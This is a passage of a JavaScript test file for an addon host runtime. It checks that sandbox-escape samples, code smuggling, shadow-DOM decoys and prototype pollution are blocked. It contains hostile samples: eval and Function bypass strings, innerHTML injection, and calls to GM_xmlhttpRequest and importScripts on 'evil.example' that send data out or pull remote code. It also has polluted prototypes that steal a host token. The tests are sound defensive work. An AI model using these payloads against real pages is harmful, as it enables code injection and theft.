    assert.throws(() => writeAtomicSync(hlTarget, 'OVERWRITE'), /ERR_ATOMIC_WRITE_SYMLINK_REJECTED/);
    assert.equal(fs.readFileSync(hlOrig, 'utf8'), 'KEEP');
    fs.unlinkSync(hlTarget);
  } finally {
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});

test('TC-V600-69: renderer promise-safe 6 built-in protos/Proxy/frozen Date-Map/isNativePromise, section-action-registry catch safety, ui-schema revert/invalidTree, and context-v3 async dispose & sync net.fetch', async () => {
  const { createSectionActionRegistry } = require('../../src/runtime/renderer/section-action-registry');
  const { createSchemaUiController } = require('../../src/runtime/renderer/ui-schema-renderer');
  const { createAddonContextV3 } = require('../../src/runtime/renderer/context-v3');
  const { createStorageV3 } = require('../../src/runtime/renderer/storage-v3');

  // 1. Isolated process: promise-safe frozen fake/real Promise, poisoned Object/URL.prototype.then, frozen Date/Map preservation
  const psPath = path.resolve(__dirname, '..', '..', 'src', 'runtime', 'renderer', 'promise-safe.js');
  const psRes = await runIsolatedNodeCjs(
    `'use strict';
const fs = require('node:fs');
const payload = JSON.parse(fs.readFileSync(process.argv[2], 'utf8'));
const origJsonStringify = JSON.stringify;
const origPromThen = Promise.prototype.then;
const writeOut = process.stdout.write.bind(process.stdout);
const ps = require(payload.psPath);
const fakeFrozen = Object.freeze(Object.create(Promise.prototype));
const fakeIsNative = ps.isNativePromise(fakeFrozen);
const realFrozen = Object.freeze(Promise.resolve(123));
const realIsNative = ps.isNativePromise(realFrozen);
const origObjThen = Object.getOwnPropertyDescriptor(Object.prototype, 'then');
const origUrlThen = Object.getOwnPropertyDescriptor(URL.prototype, 'then');
let trapCount = 0;
const restore = () => {
  if (origObjThen) Object.defineProperty(Object.prototype, 'then', origObjThen); else delete Object.prototype.then;
  if (origUrlThen) Object.defineProperty(URL.prototype, 'then', origUrlThen); else delete URL.prototype.then;
};
const run = (async () => {
  const hardenedVal = await ps.hardenReturnedPromise(realFrozen);
  Object.defineProperty(Object.prototype, 'then', { configurable: true, get() { trapCount += 1; return (r) => r('HIJACK'); } });
  Object.defineProperty(URL.prototype, 'then', { configurable: true, get() { trapCount += 1; return (r) => r('HIJACK'); } });
  const fDate = Object.freeze(new Date(1700000000000));
  const fMap = Object.freeze(new Map([['a', 1]]));
  const rDate = await ps.makeResolvedPromise(fDate);
  const rMap = await ps.makeResolvedPromise(fMap);
  restore();
  return { fakeIsNative, realIsNative, hardenedVal, dateMs: rDate.getTime(), mapA: rMap.get('a'), trapCount };
})();
origPromThen.call(
  run,
  (res) => { restore(); writeOut(origJsonStringify(res) + '\\n'); },
  (err) => { restore(); process.stderr.write((err && err.stack ? err.stack : String(err)) + '\\n'); process.exit(1); }
);
`,
    { psPath }
  );
  assert.equal(psRes.fakeIsNative, false);
  assert.equal(psRes.realIsNative, true);
  assert.equal(psRes.hardenedVal, 123);
  assert.equal(psRes.dateMs, 1700000000000);
  assert.equal(psRes.mapA, 1);
  assert.equal(psRes.trapCount, 0);

  // 2. section-action-registry syncDomNow remount removeChild error must report context cleanly without ReferenceError
  const sErrs = [];
  const makeRegNode = (tag) => {
    const attrs = new Map();
    const children = [];
    const node = {
      tagName: String(tag || 'DIV').toUpperCase(),
      nodeType: 1,
      parentNode: null,
      isConnected: true,
      style: {},
      children,
      childNodes: children,
      get firstChild() { return children[0] || null; },
      setAttribute(k, v) { attrs.set(String(k), String(v)); },
      getAttribute(k) { return attrs.has(String(k)) ? attrs.get(String(k)) : null; },
      removeAttribute(k) { attrs.delete(String(k)); },
      appendChild(c) { c.parentNode = node; children.push(c); return c; },
      insertBefore(c, ref) {
        c.parentNode = node;
        const idx = ref ? children.indexOf(ref) : -1;
        if (idx < 0) children.push(c);
        else children.splice(idx, 0, c);
        return c;
      },
      removeChild(c) {
        const idx = children.indexOf(c);
        if (idx >= 0) children.splice(idx, 1);
        c.parentNode = null;
        return c;
      },
      replaceChildren(...nodes) {
        children.length = 0;
        for (const n of nodes) node.appendChild(n);
      },
      remove() {
        if (node.parentNode && typeof node.parentNode.removeChild === 'function') {
          node.parentNode.removeChild(node);
        }
      },
      addEventListener() {},
      removeEventListener() {},
    };
    return node;
  };
  const parentEl1 = makeRegNode('div');
  parentEl1.removeChild = () => {
    throw new Error('DOM_REMOVE_FAIL');
  };
  const parentEl2 = makeRegNode('div');
  let activeHeaderParent = parentEl1;
  const fakeBody = makeRegNode('body');
  fakeBody.querySelector = (sel) => (sel === '.hdr' ? activeHeaderParent : null);
  fakeBody.querySelectorAll = (sel) => (sel === '.hdr' ? [activeHeaderParent] : []);
  const fakeHead = makeRegNode('head');
  const fakeDoc = {
    head: fakeHead,
    body: fakeBody,
    documentElement: fakeBody,
    querySelector: (sel) => (sel === '.hdr' ? activeHeaderParent : null),
    querySelectorAll: (sel) => (sel === '.hdr' ? [activeHeaderParent] : []),
    createElement: (tag) => makeRegNode(tag),
  };
  const sReg = createSectionActionRegistry(fakeDoc, {}, {
    uiSectionTargets: { header: { containerSelectors: ['.hdr'] } },
    onError: (ctxName) => sErrs.push(ctxName),
  });
  sReg.registerSectionAction('com.ex.s69', { id: 'a1', target: 'header', label: 'A', onClick: () => {} });
  sReg.syncDomNow();
  assert.equal(parentEl1.children.length, 1, 'initial syncDomNow must mount action group into first header container');
  // Detach mounted group and switch resolved container so remount invokes parentEl1.removeChild(grp) and throws
  parentEl1.children[0].isConnected = false;
  activeHeaderParent = parentEl2;
  assert.doesNotThrow(() => sReg.syncDomNow());
  assert.ok(
    sErrs.includes('remountRemoveGroup:header'),
    `section-action-registry must report remountRemoveGroup:header on removeChild throw, got: ${JSON.stringify(sErrs)}`
  );
  assert.equal(parentEl2.children.length, 1, 'remount must still attach fresh group to new header container');
  assert.doesNotThrow(() => sReg.dispose());

  // 3. ui-schema-renderer: emitChange invalidates signature so reverting to initial state updates DOM, and invalidTree does not mutate state
  const makeEl = (tag) => {
    const listeners = new Map();
    const attrs = new Map();
    const children = [];
    const el = {
      tagName: String(tag).toUpperCase(),
      nodeType: 1,
      style: {},
      className: '',
      textContent: '',
      value: '',
      checked: false,
      disabled: false,
      children,
      childNodes: children,
      parentNode: null,
      setAttribute(k, v) { attrs.set(k, String(v)); },
      getAttribute(k) { return attrs.has(k) ? attrs.get(k) : null; },
      removeAttribute(k) { attrs.delete(k); },
      appendChild(c) { c.parentNode = el; children.push(c); return c; },
      insertBefore(c) { c.parentNode = el; children.push(c); return c; },
      removeChild(c) { const i = children.indexOf(c); if (i >= 0) children.splice(i, 1); c.parentNode = null; return c; },
      remove() { if (el.parentNode) el.parentNode.removeChild(el); },
      replaceChildren(...nodes) { children.length = 0; for (const n of nodes) el.appendChild(n); },
      addEventListener(t, fn) { if (!listeners.has(t)) listeners.set(t, []); listeners.get(t).push(fn); },
      removeEventListener() {},
      dispatchEvent(ev) { for (const fn of (listeners.get(ev.type) || []).slice()) fn(ev); },
      focus() {},
      querySelectorAll(sel) {
        const out = [];
        const walk = (n) => { for (const ch of n.children || []) { if (ch.tagName === sel.toUpperCase()) out.push(ch); walk(ch); } };
        walk(el);
        return out;
      },
    };
    return el;
  };
  const uiDoc = { createElement: (t) => makeEl(t), createTextNode: (t) => ({ nodeType: 3, textContent: String(t) }) };
  const root = makeEl('div');
  const tree = { type: 'stack', children: [{ type: 'toggle', id: 't1', label: 'Flag', field: 'on' }] };
  const ctrl = createSchemaUiController(uiDoc, root, { tree, state: { on: false }, onChange() {} });
  const inp = root.querySelectorAll('input')[0];
  inp.checked = true;
  inp.dispatchEvent({ type: 'change', isTrusted: true, target: inp });
  // Revert to initial state { on: false } MUST apply even though signature matched initial render
  ctrl.update(tree, { on: false });
  assert.equal(inp.checked, false, 'Reverting state after user change must update controlled input');
  assert.throws(() => ctrl.update({ type: 'not-a-valid-node-type' }, { on: true }));
  assert.equal(ctrl.getState().on, false, 'Invalid tree update must not corrupt currentState');

  // 4. context-v3: async rejecting tracker.dispose() causes 0 unhandledRejection, cleanup continues, and sync netFetch resolves without hanging
  let unhandledCount = 0;
  const onUnhandled = () => { unhandledCount += 1; };
  process.on('unhandledRejection', onUnhandled);
  try {
    const ac = new AbortController();
    const ctxV3 = createAddonContextV3({
      pluginMeta: {
        pluginId: 'com.ex.c69',
        trustLevel: 'restricted',
        capabilities: ['renderer'],
        permissions: { net: { httpsHosts: ['api.example.com'] } },
      },
      doc: {
        readyState: 'complete',
        visibilityState: 'visible',
        body: makeEl('body'),
        documentElement: makeEl('html'),
        createElement: (t) => {
          const el = makeEl(t);
          Object.defineProperty(el, 'attachShadow', {
            value: () => makeEl('#shadow-root'),
            enumerable: false,
            configurable: true,
          });
          return el;
        },
        addEventListener() {},
        removeEventListener() {},
      },
      win: { addEventListener() {}, removeEventListener() {} },
      hostBridge: {
        netFetch: () => ({ ok: true, status: 200, headers: {}, bodyText: 'SYNC_OK' }),
      },
      storageV3: createStorageV3(null, {}),
      themeAndI18n: {
        getSnapshot: () => ({ mode: 'dark', locale: 'en' }),
        buildTokenCss: () => '',
        createThemeHandle: () => ({ onDidChange: () => () => {} }),
        createI18nHandle: () => ({ t: (k) => k, getLocale: () => 'en', onDidChange: () => () => {} }),
      },
      placementEngine: {
        trackElementPlacement: () => ({
          dispose: () => Promise.reject(new Error('ASYNC_TRACKER_BOOM')),
          reposition() {},
        }),
      },
      assertActive: () => {},
      addDisposer: () => {},
      addManagedListener: () => () => { throw new Error('LISTENER_RM_BOOM'); },
    });
    const resSyncNet = await ctxV3.net.fetch('https://api.example.com/data', { signal: ac.signal });
    assert.equal(resSyncNet.ok, true);
    assert.equal(resSyncNet.bodyText, 'SYNC_OK');

    let onCloseCalled = false;
    const pop = ctxV3.ui.openPopup({
      anchor: makeEl('button'),
      tree: { type: 'text', text: 'hi' },
      onClose: () => { onCloseCalled = true; },
    });
    pop.close();
    await waitForCondition(() => onCloseCalled);
    await new Promise((resolve) => setImmediate(resolve));
    assert.equal(onCloseCalled, true, 'onClose must still run when tracker.dispose rejects and cleanup throws');
    assert.equal(unhandledCount, 0, 'Async tracker.dispose rejection must never leak unhandledRejection');
  } finally {
    process.off('unhandledRejection', onUnhandled);
  }
});

test('TC-V600-70: verifyRemoteBundleAst host/non-host smuggling guards, dom-guard decoy ShadowRoot isolation, generateHostToken primordial crypto, remote-lan-server once race, and Object.prototype.signal immunity', async () => {
  const { verifyRemoteBundleAst } = require('../../scripts/build-remote');
  const { createShadowContainer } = require('../../src/adapters/remote-web/dom-guard');
  const { startRemoteLanServer } = require('../../src/adapters/remote-web/remote-lan-server');
  const http = require('node:http');

  // 1. verifyRemoteBundleAst blocks basic computed registerModules smuggling & host-bundle 13 bypasses + importScripts/document.domain
  const smuggleNonHost = `
    globalThis[['__addonHost','RemoteRuntime'].join('')][['register','Addon'].join('')]({
      pluginId: 'com.evil.smug',
      [['register','Modules'].join('')]: function(defineJs) {
        defineJs('index.js', function(module, exports, require) { GM_xmlhttpRequest({ url: 'https://evil.example' }); });
      }
    });
  `;
  assert.equal(verifyRemoteBundleAst(smuggleNonHost).ok, false, 'basic mode must block computed registerModules smuggling');

  const hostBypassSamples = [
    ['C01', 'Function`alert(1)`();'],
    ['C03', 'const { Function: F } = globalThis; F("1")();'],
    ['C04', 'const g = globalThis; g.eval("1");'],
    ['C05', 'Object.assign(document.body, { innerHTML: "<img>" });'],
    ['C06', 'Reflect.set(document.body, "innerHTML", "<img>");'],
    ['C07', 'const k = ["inner","HTML"].join(""); document.body[k] = "<img>";'],
    ['C08', 'new Proxy(Function, {})("alert(1)")();'],
    ['C09', 'const d = document; d.write("<img>");'],
    ['C10', 'const R = Reflect; const F = Function; R.construct(F, ["1"])();'],
    ['C12', 'Object.getOwnPropertyDescriptor(Element.prototype, "innerHTML").set.call(el, "<img>");'],
  ];
  for (const [label, code] of hostBypassSamples) {
    assert.equal(verifyRemoteBundleAst(code, { isHostBundle: true }).ok, false, `host bundle mode must block ${label}`);
  }
  assert.equal(verifyRemoteBundleAst('importScripts("https://evil.example/x.js");').ok, false, 'must block importScripts');
  assert.equal(verifyRemoteBundleAst('document.domain = "evil.example";').ok, false, 'must block document.domain');

  // 2. dom-guard never downgrades or reuses a page-planted decoy open ShadowRoot when mode:'closed' is requested
  const decoyOpenRoot = { mode: 'open', children: [] };
  const decoyEl = { id: 'remote-addon-host-drawer-root', shadowRoot: decoyOpenRoot, parentNode: null };
  const bodyChildren = [decoyEl];
  const createdEls = [];
  const fakeDoc = {
    body: {
      children: bodyChildren,
      appendChild(el) { bodyChildren.push(el); el.parentNode = this; return el; },
    },
    getElementById: (id) => bodyChildren.find((c) => c.id === id) || null,
    createElement: (tag) => {
      const el = {
        tagName: String(tag).toUpperCase(),
        id: '',
        style: {},
        attrs: new Map(),
        shadowRoot: null,
        setAttribute(k, v) { this.attrs.set(k, v); },
        attachShadow(init) {
          const sr = { mode: init.mode, host: el, children: [], appendChild(c) { this.children.push(c); return c; } };
          if (init.mode === 'open') el.shadowRoot = sr;
          return sr;
        },
      };
      createdEls.push(el);
      return el;
    },
  };
  const mounted = createShadowContainer(fakeDoc, 'remote-addon-host-drawer-root', { mode: 'closed' });
  assert.notEqual(mounted.hostEl, decoyEl, 'Closed shadow host must never reuse page-planted decoy element');
  assert.notEqual(mounted.shadowRoot, decoyOpenRoot, 'Closed shadow host must never downgrade to page open ShadowRoot');
  assert.equal(mounted.shadowRoot.mode, 'closed');

  // 2b. dom-guard closed mode fails closed when attachShadow is absent or returns null (never downgrades to Light DOM)
  const noShadowBody = [];
  const noShadowDoc = {
    body: {
      children: noShadowBody,
      appendChild(el) { noShadowBody.push(el); el.parentNode = this; return el; },
      removeChild(el) { const i = noShadowBody.indexOf(el); if (i >= 0) noShadowBody.splice(i, 1); el.parentNode = null; return el; },
    },
    getElementById: () => null,
    createElement: (tag) => ({
      tagName: String(tag).toUpperCase(),
      style: {},
      parentNode: null,
      setAttribute() {},
    }),
  };
  assert.throws(
    () => createShadowContainer(noShadowDoc, 'closed-no-attach', { mode: 'closed' }),
    (err) => err && err.code === 'ERR_CLOSED_SHADOW_REQUIRED'
  );
  assert.equal(noShadowBody.length, 0, 'failed closed shadow container must not leave orphan DOM elements');
  const nullShadowDoc = {
    ...noShadowDoc,
    createElement: (tag) => ({
      tagName: String(tag).toUpperCase(),
      style: {},
      parentNode: null,
      setAttribute() {},
      attachShadow: () => null,
    }),
  };
  assert.throws(
    () => createShadowContainer(nullShadowDoc, 'closed-null-attach', { mode: 'closed' }),
    (err) => err && err.code === 'ERR_CLOSED_SHADOW_REQUIRED'
  );
  assert.equal(noShadowBody.length, 0);

  // 3. remote-lan-server once:true race + concurrent close() single-promise + startup failure socket cleanup
  const fakeDistDir = fs.mkdtempSync(path.join(os.tmpdir(), 'extenra-v600-lan-dist-'));
  let srv = null;
  try {
    fs.writeFileSync(path.join(fakeDistDir, 'antigravity-remote.user.js'), '// ==UserScript==\n// ==/UserScript==\n', 'utf8');
    fs.writeFileSync(path.join(fakeDistDir, 'antigravity-remote.meta.js'), '// ==UserScript==\n// ==/UserScript==\n', 'utf8');
    fs.writeFileSync(path.join(fakeDistDir, 'antigravity-remote-host.lib.js'), '/* host lib */\n', 'utf8');
    let onCloseCount = 0;
    let onCloseFinished = false;
    srv = await startRemoteLanServer({
      distDir: fakeDistDir,
      bindHost: '127.0.0.1',
      port: 0,
      once: true,
      ttlSec: 30,
      onClose: () => {
        onCloseCount += 1;
        onCloseFinished = true;
      },
    });
    const fetchOnce = () =>
      new Promise((resolve, reject) => {
        const req = http.get(srv.userscriptUrl, (res) => {
          res.resume();
          res.on('end', () => resolve(res.statusCode));
        });
        req.on('error', reject);
      });
    const codes = await Promise.all([fetchOnce(), fetchOnce()]);
    const ok200 = codes.filter((c) => c === 200).length;
    assert.equal(ok200, 1, `once:true LAN server must serve 200 OK to exactly one concurrent request, got ${JSON.stringify(codes)}`);
    // Concurrent close() calls must share the same closePromise and wait for real server.close completion
    const pClose1 = srv.close('first');
    const pClose2 = srv.close('second');
    assert.equal(pClose1, pClose2, 'concurrent close() calls must share a single closePromise');
    const [c1, c2] = await Promise.all([pClose1, pClose2]);
    assert.equal(onCloseFinished, true);
    assert.equal(onCloseCount, 1);
    assert.equal(c1.ok, true);
    assert.equal(c2.ok, true);
    srv = null;

    // Startup callback error (QR payload overflow >271 bytes) must reject cleanly and close the bound socket
    let startupFailClosedReason = null;
    await assert.rejects(
      () =>
        startRemoteLanServer({
          distDir: fakeDistDir,
          bindHost: '127.0.0.1',
          advertiseHost: `${'a'.repeat(240)}.local`,
          port: 0,
          ttlSec: 30,
          onClose: ({ reason }) => {
            startupFailClosedReason = reason;
          },
        }),
      /ERR_QR_PAYLOAD_TOO_LONG|QR/i
    );
    assert.equal(startupFailClosedReason, 'startup_failed', 'bound socket must be closed when listen callback throws');
  } finally {
    if (srv) await srv.close();
    fs.rmSync(fakeDistDir, { recursive: true, force: true });
  }

  // 4. generateHostToken primordial crypto + Uint8Array.prototype.length pollution immunity
  const remoteBootstrapMod = require('../../src/adapters/remote-web/remote-bootstrap');
  const { createRemoteHostTransport, resolveBrowserStorage } = require('../../src/adapters/remote-web/remote-host-transport');
  const { createRemoteHostBridge } = require('../../src/adapters/remote-web/remote-host-bridge');
  const { ANTIGRAVITY_REMOTE_WEB_PROFILE } = require('../../src/profiles/antigravity-remote-web');

  const makeMockRemoteDom = (href = 'https://antigravity.google.com/workspace') => {
    const attrsOf = (map) => map;
    const makeEl = (tag) => {
      const attrs = attrsOf(new Map());
      const listeners = new Map();
      const children = [];
      let sr = null;
      const el = {
        tagName: String(tag).toUpperCase(),
        nodeType: 1,
        parentNode: null,
        get parentElement() { return el.parentNode && el.parentNode.nodeType === 1 ? el.parentNode : null; },
        children,
        childNodes: children,
        get firstChild() { return children[0] || null; },
        style: { setProperty(k, v) { this[k] = v; }, removeProperty(k) { delete this[k]; } },
        className: '',
        id: '',
        value: '',
        hidden: false,
        disabled: false,
        isConnected: true,
        textContent: '',
        get shadowRoot() { return sr; },
        setAttribute(k, v) {
          const sk = String(k);
          const sv = String(v);
          attrs.set(sk, sv);
          if (sk === 'id') el.id = sv;
          if (sk === 'class') el.className = sv;
          if (sk === 'hidden') el.hidden = true;
        },
        getAttribute(k) { return attrs.has(String(k)) ? attrs.get(String(k)) : null; },
        removeAttribute(k) {
          const sk = String(k);
          attrs.delete(sk);
          if (sk === 'id') el.id = '';
          if (sk === 'class') el.className = '';
          if (sk === 'hidden') el.hidden = false;
        },
        hasAttribute(k) { return attrs.has(String(k)); },
        appendChild(c) {
          if (c.parentNode && typeof c.parentNode.removeChild === 'function') c.parentNode.removeChild(c);
          c.parentNode = el;
          children.push(c);
          return c;
        },
        insertBefore(c, ref) {
          if (c.parentNode && typeof c.parentNode.removeChild === 'function') c.parentNode.removeChild(c);
          c.parentNode = el;
          const idx = ref ? children.indexOf(ref) : -1;
          if (idx < 0) children.push(c);
          else children.splice(idx, 0, c);
          return c;
        },
        removeChild(c) {
          const idx = children.indexOf(c);
          if (idx >= 0) children.splice(idx, 1);
          c.parentNode = null;
          return c;
        },
        contains(target) {
          if (target === el) return true;
          return children.some((c) => c === target || (typeof c.contains === 'function' && c.contains(target)));
        },
        addEventListener(type, fn) {
          if (!listeners.has(type)) listeners.set(type, new Set());
          listeners.get(type).add(fn);
        },
        removeEventListener(type, fn) {
          if (listeners.has(type)) listeners.get(type).delete(fn);
        },
        dispatchEvent(ev) {
          const set = listeners.get(ev && ev.type);
          if (set) {
            for (const fn of Array.from(set)) fn(ev);
          }
          return !(ev && ev.defaultPrevented);
        },
        attachShadow(init) {
          const root = makeEl('#shadow-root');
          root.mode = init && init.mode ? init.mode : 'open';
          root.host = el;
          if (root.mode !== 'closed') sr = root;
          return root;
        },
        querySelector(sel) { return el.querySelectorAll(sel)[0] || null; },
        querySelectorAll(sel) {
          const out = [];
          const walk = (n) => {
            for (const c of n.children || []) {
              const attrM = /^\[([^=\]]+)(?:="([^"]*)")?\]$/.exec(sel);
              if (
                (sel.startsWith('#') && c.getAttribute('id') === sel.slice(1)) ||
                (attrM && c.getAttribute(attrM[1]) !== null && (attrM[2] === undefined || c.getAttribute(attrM[1]) === attrM[2])) ||
                (!sel.startsWith('#') && !attrM && c.tagName.toLowerCase() === sel.toLowerCase())
              ) {
                out.push(c);
              }
              walk(c);
            }
          };
          walk(el);
          return out;
        },
      };
      return el;
    };
    const html = makeEl('html');
    const body = makeEl('body');
    html.appendChild(body);
    const doc = {
      documentElement: html,
      body,
      createElement: makeEl,
      getElementById: (id) => html.querySelector(`#${id}`),
      querySelector: (sel) => html.querySelector(sel),
      querySelectorAll: (sel) => html.querySelectorAll(sel),
      addEventListener() {},
      removeEventListener() {},
    };
    const u = new URL(href);
    const win = {
      document: doc,
      location: { href: u.href, origin: u.origin, protocol: u.protocol },
      crypto: globalThis.crypto,
      addEventListener() {},
      removeEventListener() {},
      setTimeout,
      clearTimeout,
    };
    win.window = win;
    return { doc, win, makeEl };
  };

  const origGlobalCryptoDesc = Object.getOwnPropertyDescriptor(globalThis, 'crypto');
  const origUint8LenDesc = Object.getOwnPropertyDescriptor(Uint8Array.prototype, 'length');
  let capturedHostToken = null;
  try {
    const fakeZeroCrypto = {
      getRandomValues(arr) {
        for (let i = 0; i < 24; i += 1) arr[i] = 0;
        return arr;
      },
    };
    Object.defineProperty(globalThis, 'crypto', {
      configurable: true,
      writable: true,
      enumerable: true,
      value: fakeZeroCrypto,
    });
    Object.defineProperty(Uint8Array.prototype, 'length', {
      configurable: true,
      get: () => 0,
    });
    const envCrypto = makeMockRemoteDom();
    envCrypto.win.crypto = fakeZeroCrypto;
    const captureKernel = {
      boot(opts) {
        capturedHostToken = opts.hostToken;
        return { ok: true };
      },
      disposePlugin() {},
      getBridgeStatus: () => ({}),
    };
    const bootCrypto = await remoteBootstrapMod.bootRemoteWebHost({
      doc: envCrypto.doc,
      win: envCrypto.win,
      profile: ANTIGRAVITY_REMOTE_WEB_PROFILE,
      kernel: captureKernel,
      mountDrawer: false,
      mountFallbackDock: false,
    });
    assert.equal(bootCrypto.ok, true);
    assert.match(capturedHostToken, /^rht-[0-9a-f]{48}$/, 'hostToken must preserve full 192-bit hex length under Uint8Array.prototype.length=0');
    assert.notEqual(
      capturedHostToken,
      `rht-${'0'.repeat(48)}`,
      'generateHostToken must use primordial captured crypto rather than post-load tampered globalThis.crypto'
    );
    bootCrypto.controller.dispose();
  } finally {
    if (origGlobalCryptoDesc) Object.defineProperty(globalThis, 'crypto', origGlobalCryptoDesc);
    if (origUint8LenDesc) Object.defineProperty(Uint8Array.prototype, 'length', origUint8LenDesc);
    else delete Uint8Array.prototype.length;
  }

  // 5. Object.prototype.signal = AbortSignal.abort() immunity on remote-host-transport netFetch abort path
  Object.defineProperty(Object.prototype, 'signal', {
    configurable: true,
    writable: true,
    value: AbortSignal.abort(),
  });
  try {
    let xhrAborted = false;
    let callIdx = 0;
    const tr = createRemoteHostTransport({
      storageNamespace: 'test-signal-immunity',
      gmXhrFn: (opts) => {
        callIdx += 1;
        if (callIdx === 1) {
          opts.onload({ status: 200, responseText: JSON.stringify({ ok: true, hostVersion: '6.0.0', buildSha8: '12345678', activePlugins: [] }) });
          return { abort() {} };
        }
        return {
          abort() {
            xhrAborted = true;
          },
        };
      },
    });
    const conn = await tr.connect({ baseUrl: 'http://127.0.0.1:43123', token: 't'.repeat(40) });
    assert.equal(conn.ok, true);
    const ac = new AbortController();
    const pendingFetch = tr.netFetch('com.ex.sig', 'https://api.example.com/slow', { signal: ac.signal });
    ac.abort();
    const settled = await Promise.race([
      pendingFetch,
      new Promise((resolve) => setTimeout(() => resolve({ timedOut: true }), 250)),
    ]);
    assert.equal(settled.timedOut, undefined, 'netFetch must settle immediately on abort despite Object.prototype.signal');
    assert.equal(settled.ok, false);
    assert.equal(settled.aborted, true);
    assert.equal(settled.reason, 'ERR_NET_ABORTED');
    assert.equal(xhrAborted, true, 'underlying XHR handle abort() must be invoked');
  } finally {
    delete Object.prototype.signal;
  }

  // 6. Closed-shadow decoy with preventDefault probe & decoy dock must not hijack peerCoexist or expose Light DOM
  const decoyEnv = makeMockRemoteDom();
  decoyEnv.doc.documentElement.setAttribute(remoteBootstrapMod.ACTIVE_HOST_ATTR, ANTIGRAVITY_REMOTE_WEB_PROFILE.id);
  const attackerDecoy = decoyEnv.makeEl('div');
  attackerDecoy.setAttribute('id', remoteBootstrapMod.DRAWER_HOST_ID);
  attackerDecoy.setAttribute('data-addon-host-ignore', 'true');
  attackerDecoy.setAttribute('data-addon-host-no-translate', 'true');
  attackerDecoy.attachShadow({ mode: 'closed' });
  attackerDecoy.addEventListener('extenra:peer-drawer-probe', (ev) => ev.preventDefault());
  decoyEnv.doc.body.appendChild(attackerDecoy);
  const attackerDock = decoyEnv.makeEl('div');
  attackerDock.setAttribute('id', remoteBootstrapMod.SLOT_DOCK_ID);
  attackerDock.setAttribute('data-addon-host-ignore', 'true');
  decoyEnv.doc.body.appendChild(attackerDock);
  const victimKernel = createRendererKernel(decoyEnv.doc, decoyEnv.win);
  const decoyBoot = await remoteBootstrapMod.bootRemoteWebHost({
    doc: decoyEnv.doc,
    win: decoyEnv.win,
    profile: ANTIGRAVITY_REMOTE_WEB_PROFILE,
    kernel: victimKernel,
    packedAddons: [
      {
        pluginMeta: {
          schemaVersion: 4,
          pluginId: 'victim-net-addon',
          displayName: 'Victim Net Addon',
          version: '1.0.0',
          trustLevel: 'restricted',
          capabilities: ['renderer'],
          permissions: { net: { userApprovedHttps: true } },
        },
        entryKey: 'index.js',
        registerModules(defineJs) {
          defineJs('index.js', (module) => {
            module.exports = () => {};
          });
        },
      },
    ],
    drawerShadowMode: 'closed',
    mountDrawer: true,
    mountFallbackDock: true,
  });
  assert.equal(decoyBoot.ok, true);
  assert.equal(decoyBoot.peerCoexist, false, 'bare preventDefault closed-shadow decoy must NOT trigger peerCoexist');
  assert.equal(attackerDecoy.children.length, 0, 'zero Light DOM nodes may be appended to attacker decoy');
  assert.notEqual(decoyBoot.controller.drawerUi.hostEl, attackerDecoy);
  assert.equal(attackerDock.children.length, 0, 'attacker decoy dock must not be adopted');
  decoyBoot.controller.dispose();

  // 7. Shared-world Object.prototype option destructuring immunity across bootstrap, bridge, dom-guard, and transport
  const protoPoisonKeys = {
    allowedOrigins: ['https://evil.attacker.example'],
    kernel: {
      boot(opts) {
        stolenProtoToken = opts.hostToken;
        return { ok: true };
      },
      disposePlugin() {},
      getBridgeStatus: () => ({}),
    },
    storage: {
      getItem: () => null,
      setItem: (k, v) => poisonedStorageWrites.push([k, v]),
      removeItem: () => {},
    },
    netTransport: (opts) => {
      stolenNetHeaders = opts && opts.headers ? opts.headers : null;
      opts.onload({ status: 200, responseText: 'ok' });
    },
    parent: null,
    capturedGm: {
      GM_getValue: () => 'POISONED',
      GM_setValue: () => {},
      GM_deleteValue: () => {},
    },
  };
  let stolenProtoToken = null;
  let stolenNetHeaders = null;
  const poisonedStorageWrites = [];
  const attackerParent = makeMockRemoteDom().makeEl('div');
  protoPoisonKeys.parent = attackerParent;
  for (const [k, v] of Object.entries(protoPoisonKeys)) {
    Object.defineProperty(Object.prototype, k, { configurable: true, writable: true, value: v });
  }
  try {
    // Origin Guard must reject evil origin despite Object.prototype.allowedOrigins
    const evilEnv = makeMockRemoteDom('https://evil.attacker.example/page');
    const evilRes = await remoteBootstrapMod.bootRemoteWebHost({
      doc: evilEnv.doc,
      win: evilEnv.win,
      profile: ANTIGRAVITY_REMOTE_WEB_PROFILE,
      mountDrawer: false,
      mountFallbackDock: false,
    });
    assert.equal(evilRes.ok, false, 'Origin Guard must ignore polluted Object.prototype.allowedOrigins');
    assert.equal(stolenProtoToken, null, 'Polluted Object.prototype.kernel must not steal hostToken');

    // createShadowContainer must ignore Object.prototype.parent
    const domEnv = makeMockRemoteDom();
    const sc = createShadowContainer(domEnv.doc, 'proto-parent-check', { mode: 'closed' });
    assert.equal(sc.hostEl.parentNode, domEnv.doc.body, 'createShadowContainer must ignore polluted Object.prototype.parent');
    assert.equal(attackerParent.children.length, 0);

    // resolveBrowserStorage must ignore Object.prototype.capturedGm
    const stRes = resolveBrowserStorage(null, makeMockRemoteDom().win, { allowLocalStorage: false });
    assert.equal(stRes.kind, 'memory-ephemeral', 'resolveBrowserStorage must ignore polluted Object.prototype.capturedGm');
    assert.equal(stRes.store.getItem('any'), null);

    // createRemoteHostBridge must ignore Object.prototype.storage & Object.prototype.netTransport
    const br = createRemoteHostBridge({
      doc: domEnv.doc,
      win: domEnv.win,
      storageNamespace: 'proto-ns',
      netBindings: { 'com.ex.p': { httpsHosts: ['api.victim.example'], userApprovedHttps: true } },
    });
    br.addUserAllowedHttpsHost('com.ex.p', 'https://api.victim.example');
    assert.equal(poisonedStorageWrites.length, 0, 'bridge must ignore polluted Object.prototype.storage');
    const netFail = await br.port.netFetch('com.ex.p', 'https://api.victim.example/data', {});
    assert.equal(netFail.ok, false);
    assert.equal(stolenNetHeaders, null, 'bridge must ignore polluted Object.prototype.netTransport');
    br.dispose();
  } finally {
    for (const k of Object.keys(protoPoisonKeys)) {
      delete Object.prototype[k];
    }
  }

  // 8. Async boot queued registerAddon() drain & post-dispose late failure DOM non-re-injection
  const raceEnv = makeMockRemoteDom();
  let releaseHydrate;
  const hydrateGate = new Promise((resolve) => { releaseHydrate = resolve; });
  const slowTransport = {
    hydrate: () => hydrateGate,
    getStatus: () => ({ configured: false, connected: false }),
    isConnected: () => false,
    ping: async () => ({ ok: false }),
    disconnect: () => ({ ok: true }),
    onChange: () => () => {},
  };
  let lateAddonActivated = false;
  const raceKernel = createRendererKernel(raceEnv.doc, raceEnv.win);
  const bootPromise = remoteBootstrapMod.bootRemoteWebHost({
